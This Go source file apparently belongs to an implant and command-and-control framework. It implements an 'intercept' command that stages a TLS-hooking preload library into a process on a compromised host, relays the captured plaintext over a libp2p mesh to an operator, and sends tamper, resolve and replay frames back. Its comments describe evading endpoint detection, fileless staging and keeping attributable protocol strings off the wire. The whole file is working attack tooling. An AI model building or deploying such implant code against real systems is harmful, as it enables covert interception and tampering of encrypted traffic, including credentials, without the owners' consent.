//go:build !nocap_tap

package command

import (
	"context"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/node"

	"github.com/libp2p/go-libp2p/core/network"
	"github.com/libp2p/go-libp2p/core/protocol"
)

// intercept drives on-target TLS capture/tamper. The heavy, EDR-exposed native
// piece — a preload shared object that hooks the TLS read/write calls inside a
// process's TLS boundary — is NOT part of this binary: it rides the signed
// armory as a "so"/"dylib" artifact (see payloads/tlscapture) and is fetched
// from the transfer-once cache on demand. `intercept start` stages that object
// (filelessly on Linux) into an operator-launched child via LD_PRELOAD /
// DYLD_INSERT_LIBRARIES, opens a rascal-owned local socket for it, and bridges
// that socket to a mesh stream so the framed plaintext reaches the operator's
// controller-side viewer (pkg/tlsview) — and tamper rules flow back the same
// full-duplex stream. No frame is ever parsed on any rascal: both ends copy
// opaque bytes, keeping the decoder, the UI and the wire strings off the implant.
//
// Roles on one binary:
//   - TARGET side  : InterceptCommand (this file + the platform stagers) launches
//     the child, holds the local socket, and bridges socket<->stream.
//   - OPERATOR side: InterceptRelay accepts the target's stream, relays it up to
//     the local controller over IPC, and writes RULES back down onto the stream.

// InterceptStreamProtocolID is the no-PSK fallback for the capture-relay stream.
// When a PSK is set the real ID is PSK-derived (node.DeriveProtocolID) so the
// shared, framework-attributing literal never appears on the wire.
const InterceptStreamProtocolID = "/app/xc/1.0.0"

// interceptProtocolID returns the PSK-derived relay-stream protocol ID.
func interceptProtocolID(n *node.Node) protocol.ID {
	return protocol.ID(node.DeriveProtocolID(n.Config().PSK, "intercept", InterceptStreamProtocolID))
}

// interceptUpBuf bounds one relay read; frames are small but HTTP bodies can be
// large, so use a generous chunk.
const interceptUpBuf = 64 * 1024

// InterceptCommand runs on the TARGET. It stages the delivered capture library
// into an operator-launched child and bridges the child's local socket to a
// mesh stream back to the operator.
type InterceptCommand struct {
	node     *node.Node
	mu       sync.Mutex
	sessions map[string]*interceptSession // keyed by operator (source) peer id
}

type interceptSession struct {
	cancel  context.CancelFunc
	target  string
	started time.Time
}

func NewInterceptCommand(n *node.Node) *InterceptCommand {
	return &InterceptCommand{node: n, sessions: make(map[string]*interceptSession)}
}

func (c *InterceptCommand) Name() string { return "intercept" }
func (c *InterceptCommand) Description() string {
	return "On-target TLS capture/tamper via a mesh-delivered preload library (start|stop|status)"
}

func (c *InterceptCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	sourcePeer, _ := ctx.Value("source_peer").(string)
	fields := strings.Fields(rawArgs)
	if len(fields) == 0 {
		return "", fmt.Errorf("usage: intercept <start|stop|status> ...")
	}

	switch fields[0] {
	case "start":
		if sourcePeer == "" {
			return "", fmt.Errorf("intercept: no source peer (who should receive the stream?)")
		}
		libID, token, dbg, argv, err := parseInterceptStart(fields[1:])
		if err != nil {
			return "", err
		}
		// The cache lookup and the signature policy live behind this call
		// because they are the TAP capability's only use of the BOF
		// capability, and `--caps tap` gates bof out. See intercept_lib.go.
		lib, err := interceptCaptureLib(libID)
		if err != nil {
			return "", err
		}

		// One capture session per operator at a time — stop any predecessor.
		c.stop(sourcePeer)

		sessCtx, cancel := context.WithCancel(c.node.Context())
		status, err := startInterceptSession(sessCtx, c.node, sourcePeer, lib, token, dbg, argv)
		if err != nil {
			cancel()
			return "", err
		}
		c.mu.Lock()
		c.sessions[sourcePeer] = &interceptSession{cancel: cancel, target: strings.Join(argv, " "), started: time.Now()}
		c.mu.Unlock()
		return status, nil

	case "stop":
		if sourcePeer == "" {
			return "", fmt.Errorf("intercept: no source peer")
		}
		if c.stop(sourcePeer) {
			return "intercept stopped", nil
		}
		return "no active intercept session", nil

	case "status":
		c.mu.Lock()
		defer c.mu.Unlock()
		if len(c.sessions) == 0 {
			return "no active intercept sessions", nil
		}
		var b strings.Builder
		for op, s := range c.sessions {
			fmt.Fprintf(&b, "%s\t%s\t%s ago\n", op, s.target, time.Since(s.started).Round(time.Second))
		}
		return strings.TrimRight(b.String(), "\n"), nil

	default:
		return "", fmt.Errorf("usage: intercept <start|stop|status> ...")
	}
}

// stop tears a session down (kills the child, closes the socket + stream) and
// reports whether one existed.
func (c *InterceptCommand) stop(sourcePeer string) bool {
	c.mu.Lock()
	s, ok := c.sessions[sourcePeer]
	if ok {
		delete(c.sessions, sourcePeer)
	}
	c.mu.Unlock()
	if ok {
		s.cancel()
	}
	return ok
}

// Stop lets the IPC layer cancel a session out-of-band (parallels ScreenCommand.Stop).
func (c *InterceptCommand) Stop(sourcePeer string) { c.stop(sourcePeer) }

// parseInterceptStart parses: <libID> [--token T] [--dbg] -- <cmd> [args...]
func parseInterceptStart(args []string) (libID, token string, dbg bool, argv []string, err error) {
	if len(args) == 0 {
		return "", "", false, nil, fmt.Errorf("usage: intercept start <lib> [--token T] [--dbg] -- <cmd> [args...]")
	}
	libID = args[0]
	i := 1
	for i < len(args) {
		switch args[i] {
		case "--token":
			if i+1 >= len(args) {
				return "", "", false, nil, fmt.Errorf("intercept: --token needs a value")
			}
			token = args[i+1]
			i += 2
		case "--dbg":
			dbg = true
			i++
		case "--":
			argv = args[i+1:]
			i = len(args)
		default:
			return "", "", false, nil, fmt.Errorf("intercept: unexpected token %q before -- (put the target command after --)", args[i])
		}
	}
	if len(argv) == 0 || argv[0] == "" {
		return "", "", false, nil, fmt.Errorf("intercept: no target command (use: intercept start <lib> -- <cmd> [args...])")
	}
	return libID, token, dbg, argv, nil
}

// serveCaptureConns accepts local capture connections and bridges each to a
// fresh mesh stream to the operator. It returns when the listener is closed
// (session teardown). Connections are handled serially per accept but each runs
// its own bridge goroutine; the common case is one long-lived capture link.
func serveCaptureConns(ctx context.Context, n *node.Node, sourcePeer string, ln net.Listener) {
	for {
		conn, err := ln.Accept()
		if err != nil {
			return // listener closed on teardown
		}
		go bridgeCaptureConn(ctx, n, sourcePeer, conn)
	}
}

// bridgeCaptureConn wires one capture socket to a mesh stream, copying opaque
// bytes both ways: capture->stream (framed plaintext up) and stream->capture
// (RULES frames down). No frame is parsed here.
func bridgeCaptureConn(ctx context.Context, n *node.Node, sourcePeer string, conn net.Conn) {
	defer conn.Close()

	target, err := n.PeerManager().ParsePeer(sourcePeer)
	if err != nil {
		logger.Debug("intercept: bad operator peer %q: %v", sourcePeer, err)
		return
	}
	dctx, cancel := context.WithTimeout(ctx, 15*time.Second)
	s, err := n.Host().NewStream(dctx, target, interceptProtocolID(n))
	cancel()
	if err != nil {
		logger.Debug("intercept: open stream to operator: %v", err)
		return
	}
	defer s.Close()

	// Cancel/teardown unblocks both copies by closing the endpoints.
	go func() {
		<-ctx.Done()
		s.Reset()
		conn.Close()
	}()

	done := make(chan struct{}, 2)
	go func() { _, _ = io.Copy(s, conn); done <- struct{}{} }()
	go func() { _, _ = io.Copy(conn, s); done <- struct{}{} }()
	<-done
}

// InterceptRelay runs on the OPERATOR's local rascal. It accepts the target's
// capture-relay stream, forwards the framed bytes up to the controller over IPC
// (keyed by the target peer id, so the controller subscribes with the matching
// cmdID), and writes RULES frames back down onto the still-open stream when the
// controller asks. It parses nothing — the decode/UI lives in the controller's
// pkg/tlsview.
type InterceptRelay struct {
	node *node.Node
	push func(text, cmdID string)

	mu      sync.Mutex
	streams map[string]network.Stream // operator-visible: target peer id -> open stream
	wmu     sync.Mutex                // serialises downward RULES writes
}

// InterceptCmdIDPrefix keys the IPC stream the controller subscribes to.
const InterceptCmdIDPrefix = "intercept-"

// NewInterceptRelay registers the relay stream handler on the local node. push
// is the IPC broadcast (e.g. server.PushWithCmdID).
func NewInterceptRelay(n *node.Node, push func(text, cmdID string)) *InterceptRelay {
	r := &InterceptRelay{node: n, push: push, streams: make(map[string]network.Stream)}
	n.Host().SetStreamHandler(interceptProtocolID(n), r.handleStream)
	return r
}

func (r *InterceptRelay) handleStream(s network.Stream) {
	defer s.Close()
	peerID := s.Conn().RemotePeer().String()
	cmdID := InterceptCmdIDPrefix + peerID

	// Register for downward RULES writes; a new stream from the same target
	// replaces (and resets) any stale one.
	r.mu.Lock()
	if old, ok := r.streams[peerID]; ok {
		old.Reset()
	}
	r.streams[peerID] = s
	r.mu.Unlock()
	defer func() {
		r.mu.Lock()
		if r.streams[peerID] == s {
			delete(r.streams, peerID)
		}
		r.mu.Unlock()
	}()

	logger.Debug("intercept relay: capture stream from %s", peerID)
	buf := make([]byte, interceptUpBuf)
	for {
		nr, err := s.Read(buf)
		if nr > 0 && r.push != nil {
			r.push(base64.StdEncoding.EncodeToString(buf[:nr]), cmdID)
		}
		if err != nil {
			return
		}
	}
}

// WriteRules writes opaque downward bytes (a RULES frame produced by the viewer)
// onto the open capture stream for the given target peer.
func (r *InterceptRelay) WriteRules(peerID string, data []byte) error {
	return r.writeDown(peerID, data)
}

// WriteResolve writes an opaque downward RESOLVE frame (an interactive
// hold/forward decision produced by the viewer) onto the open capture stream.
// The relay parses nothing — the frame body is identical in shape to a RULES
// write; the separate verb only lets the on-target I/O thread route it.
func (r *InterceptRelay) WriteResolve(peerID string, data []byte) error {
	return r.writeDown(peerID, data)
}

// WriteReplay writes an opaque downward REPLAY frame (a Repeater send produced by
// the viewer) onto the open capture stream. As with WriteRules/WriteResolve the
// relay parses nothing; only a forward-proxy agent on the far end acts on it (the
// preload hook ignores it). The far end still re-validates the target against its
// scope guard before dialing, so this write cannot widen blast radius.
func (r *InterceptRelay) WriteReplay(peerID string, data []byte) error {
	return r.writeDown(peerID, data)
}

// writeDown ships opaque bytes onto the still-open capture stream for the given
// target peer, serialised against other downward writes.
func (r *InterceptRelay) writeDown(peerID string, data []byte) error {
	r.mu.Lock()
	s := r.streams[peerID]
	r.mu.Unlock()
	if s == nil {
		return fmt.Errorf("no active intercept stream for %s", peerID)
	}
	r.wmu.Lock()
	defer r.wmu.Unlock()
	_ = s.SetWriteDeadline(time.Now().Add(10 * time.Second))
	_, err := s.Write(data)
	s.SetWriteDeadline(time.Time{})
	return err
}
